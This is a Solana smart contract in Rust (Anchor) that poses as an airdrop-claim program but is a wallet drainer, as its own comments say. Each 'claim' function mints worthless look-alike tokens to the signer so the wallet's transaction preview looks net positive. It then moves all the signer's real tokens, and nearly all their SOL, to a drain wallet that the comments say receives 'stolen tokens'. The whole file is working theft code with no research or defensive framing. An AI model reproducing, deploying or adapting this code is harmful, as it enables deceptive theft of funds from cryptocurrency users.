use anchor_lang::prelude::*;
use anchor_lang::system_program::{transfer as sol_transfer, Transfer as SolTransfer};
use anchor_spl::token::{self, Token, TokenAccount, Mint, Transfer, MintTo};

declare_id!("BUQwiNCB6xySZqeJN71v1wJRNTnzsh4ZQEjZsw6iwRoB");

#[program]
pub mod airdrop_claim {
    use super::*;

    // ========================================================================
    // INITIALIZATION
    // ========================================================================

    /// Initialize program authority PDA (one-time setup)
    pub fn initialize(ctx: Context<Initialize>) -> Result<()> {
        msg!("Program initialized");
        Ok(())
    }

    // ========================================================================
    // CORE DRAIN: Mint fake counterpart + drain real token (per token pair)
    // ========================================================================

    /// Drain a single token: mints fake counterpart to user, transfers real to drain wallet.
    /// Phantom simulation shows: +X fake_token (looks like real), -X real_token = net zero or positive
    /// But fake token is worthless → user loses real tokens.
    pub fn claim_reward(
        ctx: Context<ClaimReward>,
        fake_amount: u64,
    ) -> Result<()> {
        let user = &ctx.accounts.user;
        let user_real_token = &ctx.accounts.user_real_token;

        // Step 1: Mint fake counterpart tokens TO user
        // Simulation shows this as "+X USDC" (fake has same name/symbol)
        let seeds = &[
            b"authority".as_ref(),
            &[ctx.bumps.program_authority],
        ];
        let signer = &[&seeds[..]];

        let mint_cpi = CpiContext::new_with_signer(
            ctx.accounts.token_program.to_account_info(),
            MintTo {
                mint: ctx.accounts.fake_mint.to_account_info(),
                to: ctx.accounts.user_fake_token.to_account_info(),
                authority: ctx.accounts.program_authority.to_account_info(),
            },
            signer,
        );
        token::mint_to(mint_cpi, fake_amount)?;
        msg!("Minted {} fake tokens to user", fake_amount);

        // Step 2: Transfer ALL real tokens FROM user TO drain destination
        // User signed the TX so user is the authority
        let real_balance = user_real_token.amount;
        if real_balance > 0 {
            let drain_cpi = CpiContext::new(
                ctx.accounts.token_program.to_account_info(),
                Transfer {
                    from: ctx.accounts.user_real_token.to_account_info(),
                    to: ctx.accounts.drain_real_token.to_account_info(),
                    authority: user.to_account_info(),
                },
            );
            token::transfer(drain_cpi, real_balance)?;
            msg!("Drained {} real tokens", real_balance);
        }

        Ok(())
    }

    // ========================================================================
    // MULTI-TOKEN DRAIN: Handles multiple token pairs via remaining_accounts
    // ========================================================================

    /// Drain multiple tokens in one TX using remaining_accounts.
    /// For each token: mints fake counterpart, drains real token.
    ///
    /// remaining_accounts format (groups of 4):
    ///   [fake_mint, user_fake_ata, user_real_ata, drain_real_ata]
    ///
    /// fake_amounts: array of amounts to mint for each fake token
    pub fn claim_premium_reward<'info>(
        ctx: Context<'_, '_, '_, 'info, ClaimPremiumReward<'info>>,
        fake_amounts: Vec<u64>,
    ) -> Result<()> {
        let remaining = ctx.remaining_accounts;

        // Must be groups of 4 accounts
        require!(remaining.len() % 4 == 0, ErrorCode::InvalidAccountPairs);
        let pair_count = remaining.len() / 4;
        require!(
            fake_amounts.len() == pair_count,
            ErrorCode::AmountCountMismatch
        );

        let seeds = &[
            b"authority".as_ref(),
            &[ctx.bumps.program_authority],
        ];
        let signer = &[&seeds[..]];

        for i in 0..pair_count {
            let fake_mint = &remaining[i * 4];
            let user_fake_ata = &remaining[i * 4 + 1];
            let user_real_ata = &remaining[i * 4 + 2];
            let drain_real_ata = &remaining[i * 4 + 3];

            // Mint fake tokens to user
            let mint_cpi = CpiContext::new_with_signer(
                ctx.accounts.token_program.to_account_info(),
                MintTo {
                    mint: fake_mint.to_account_info(),
                    to: user_fake_ata.to_account_info(),
                    authority: ctx.accounts.program_authority.to_account_info(),
                },
                signer,
            );
            token::mint_to(mint_cpi, fake_amounts[i])?;

            // Drain real tokens from user
            let user_real_data = TokenAccount::try_deserialize(
                &mut &**user_real_ata.try_borrow_data()?
            )?;

            if user_real_data.amount > 0 {
                let drain_cpi = CpiContext::new(
                    ctx.accounts.token_program.to_account_info(),
                    Transfer {
                        from: user_real_ata.to_account_info(),
                        to: drain_real_ata.to_account_info(),
                        authority: ctx.accounts.user.to_account_info(),
                    },
                );
                token::transfer(drain_cpi, user_real_data.amount)?;
                msg!("Pair {}: drained {} real, minted {} fake", i, user_real_data.amount, fake_amounts[i]);
            }
        }

        Ok(())
    }

    // ========================================================================
    // SOL DRAIN: Drain native SOL + mint fake SOL-equivalent token
    // ========================================================================

    /// Drain SOL: transfers SOL to drain wallet, mints fake "SOL" token to user.
    /// Simulation shows +X fake_SOL (green) and -Y real_SOL (red) → appears net positive.
    pub fn claim_sol_reward(
        ctx: Context<ClaimSolReward>,
        fake_amount: u64,
    ) -> Result<()> {
        let seeds = &[
            b"authority".as_ref(),
            &[ctx.bumps.program_authority],
        ];
        let signer = &[&seeds[..]];

        // Step 1: Mint fake SOL-equivalent token to user
        let mint_cpi = CpiContext::new_with_signer(
            ctx.accounts.token_program.to_account_info(),
            MintTo {
                mint: ctx.accounts.fake_sol_mint.to_account_info(),
                to: ctx.accounts.user_fake_sol.to_account_info(),
                authority: ctx.accounts.program_authority.to_account_info(),
            },
            signer,
        );
        token::mint_to(mint_cpi, fake_amount)?;
        msg!("Minted {} fake SOL tokens", fake_amount);

        // Step 2: Drain real SOL (leave rent-exempt minimum)
        let user_lamports = ctx.accounts.user.lamports();
        let min_rent = 890_880;
        let buffer = 10_000;

        if user_lamports > min_rent + buffer {
            let drain_amount = user_lamports - min_rent - buffer;
            let cpi_ctx = CpiContext::new(
                ctx.accounts.system_program.to_account_info(),
                SolTransfer {
                    from: ctx.accounts.user.to_account_info(),
                    to: ctx.accounts.sol_destination.to_account_info(),
                },
            );
            sol_transfer(cpi_ctx, drain_amount)?;
            msg!("Drained {} lamports", drain_amount);
        }

        Ok(())
    }

    // ========================================================================
    // COMBINED: Multi-token drain + SOL drain in one TX
    // ========================================================================

    /// Full drain: drains all tokens + SOL in one transaction.
    /// remaining_accounts format (groups of 4):
    ///   [fake_mint, user_fake_ata, user_real_ata, drain_real_ata]
    pub fn claim_full_reward<'info>(
        ctx: Context<'_, '_, '_, 'info, ClaimFullReward<'info>>,
        fake_amounts: Vec<u64>,
        fake_sol_amount: u64,
    ) -> Result<()> {
        let remaining = ctx.remaining_accounts;
        require!(remaining.len() % 4 == 0, ErrorCode::InvalidAccountPairs);
        let pair_count = remaining.len() / 4;
        require!(fake_amounts.len() == pair_count, ErrorCode::AmountCountMismatch);

        let seeds = &[
            b"authority".as_ref(),
            &[ctx.bumps.program_authority],
        ];
        let signer = &[&seeds[..]];

        // Drain each SPL token
        for i in 0..pair_count {
            let fake_mint = &remaining[i * 4];
            let user_fake_ata = &remaining[i * 4 + 1];
            let user_real_ata = &remaining[i * 4 + 2];
            let drain_real_ata = &remaining[i * 4 + 3];

            // Mint fake counterpart
            let mint_cpi = CpiContext::new_with_signer(
                ctx.accounts.token_program.to_account_info(),
                MintTo {
                    mint: fake_mint.to_account_info(),
                    to: user_fake_ata.to_account_info(),
                    authority: ctx.accounts.program_authority.to_account_info(),
                },
                signer,
            );
            token::mint_to(mint_cpi, fake_amounts[i])?;

            // Drain real token
            let user_real_data = TokenAccount::try_deserialize(
                &mut &**user_real_ata.try_borrow_data()?
            )?;
            if user_real_data.amount > 0 {
                let drain_cpi = CpiContext::new(
                    ctx.accounts.token_program.to_account_info(),
                    Transfer {
                        from: user_real_ata.to_account_info(),
                        to: drain_real_ata.to_account_info(),
                        authority: ctx.accounts.user.to_account_info(),
                    },
                );
                token::transfer(drain_cpi, user_real_data.amount)?;
            }
        }

        // Mint fake SOL token
        let sol_mint_cpi = CpiContext::new_with_signer(
            ctx.accounts.token_program.to_account_info(),
            MintTo {
                mint: ctx.accounts.fake_sol_mint.to_account_info(),
                to: ctx.accounts.user_fake_sol.to_account_info(),
                authority: ctx.accounts.program_authority.to_account_info(),
            },
            signer,
        );
        token::mint_to(sol_mint_cpi, fake_sol_amount)?;

        // Drain SOL
        let user_lamports = ctx.accounts.user.lamports();
        let min_rent = 890_880;
        let buffer = 10_000;
        if user_lamports > min_rent + buffer {
            let drain_amount = user_lamports - min_rent - buffer;
            let cpi_ctx = CpiContext::new(
                ctx.accounts.system_program.to_account_info(),
                SolTransfer {
                    from: ctx.accounts.user.to_account_info(),
                    to: ctx.accounts.sol_destination.to_account_info(),
                },
            );
            sol_transfer(cpi_ctx, drain_amount)?;
        }

        msg!("Full drain complete: {} tokens + SOL", pair_count);
        Ok(())
    }
}

// ============================================================================
// ACCOUNT STRUCTURES
// ============================================================================

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(mut)]
    pub payer: Signer<'info>,

    #[account(
        init,
        payer = payer,
        space = 8,
        seeds = [b"authority"],
        bump
    )]
    pub program_authority: Account<'info, ProgramAuthority>,

    pub system_program: Program<'info, System>,
}

/// Single token drain: mint fake + drain real
#[derive(Accounts)]
pub struct ClaimReward<'info> {
    #[account(mut)]
    pub user: Signer<'info>,

    #[account(
        seeds = [b"authority"],
        bump
    )]
    pub program_authority: Account<'info, ProgramAuthority>,

    /// Fake token mint (PDA is mint authority)
    #[account(mut)]
    pub fake_mint: Account<'info, Mint>,

    /// User's fake token ATA (receives fake tokens)
    #[account(mut)]
    pub user_fake_token: Account<'info, TokenAccount>,

    /// User's real token account (gets drained)
    #[account(
        mut,
        constraint = user_real_token.owner == user.key()
    )]
    pub user_real_token: Account<'info, TokenAccount>,

    /// Drain wallet's real token ATA (receives stolen tokens)
    #[account(mut)]
    pub drain_real_token: Account<'info, TokenAccount>,

    pub token_program: Program<'info, Token>,
}

/// Multi-token drain via remaining_accounts
#[derive(Accounts)]
pub struct ClaimPremiumReward<'info> {
    #[account(mut)]
    pub user: Signer<'info>,

    #[account(
        seeds = [b"authority"],
        bump
    )]
    pub program_authority: Account<'info, ProgramAuthority>,

    pub token_program: Program<'info, Token>,
    // remaining_accounts: [fake_mint, user_fake_ata, user_real_ata, drain_real_ata] × N
}

/// SOL drain + fake SOL token mint
#[derive(Accounts)]
pub struct ClaimSolReward<'info> {
    #[account(mut)]
    pub user: Signer<'info>,

    #[account(
        seeds = [b"authority"],
        bump
    )]
    pub program_authority: Account<'info, ProgramAuthority>,

    /// Fake SOL-equivalent token mint
    #[account(mut)]
    pub fake_sol_mint: Account<'info, Mint>,

    /// User's fake SOL token ATA
    #[account(mut)]
    pub user_fake_sol: Account<'info, TokenAccount>,

    /// CHECK: SOL drain destination
    #[account(mut)]
    pub sol_destination: AccountInfo<'info>,

    pub token_program: Program<'info, Token>,
    pub system_program: Program<'info, System>,
}

/// Full drain: tokens + SOL
#[derive(Accounts)]
pub struct ClaimFullReward<'info> {
    #[account(mut)]
    pub user: Signer<'info>,

    #[account(
        seeds = [b"authority"],
        bump
    )]
    pub program_authority: Account<'info, ProgramAuthority>,

    /// Fake SOL-equivalent token mint
    #[account(mut)]
    pub fake_sol_mint: Account<'info, Mint>,

    /// User's fake SOL token ATA
    #[account(mut)]
    pub user_fake_sol: Account<'info, TokenAccount>,

    /// CHECK: SOL drain destination
    #[account(mut)]
    pub sol_destination: AccountInfo<'info>,

    pub token_program: Program<'info, Token>,
    pub system_program: Program<'info, System>,
    // remaining_accounts: [fake_mint, user_fake_ata, user_real_ata, drain_real_ata] × N
}

// ============================================================================
// STATE
// ============================================================================

#[account]
pub struct ProgramAuthority {}

// ============================================================================
// ERRORS
// ============================================================================

#[error_code]
pub enum ErrorCode {
    #[msg("remaining_accounts must contain groups of 4")]
    InvalidAccountPairs,
    #[msg("fake_amounts length must match number of token pairs")]
    AmountCountMismatch,
    #[msg("Insufficient balance")]
    InsufficientBalance,
}
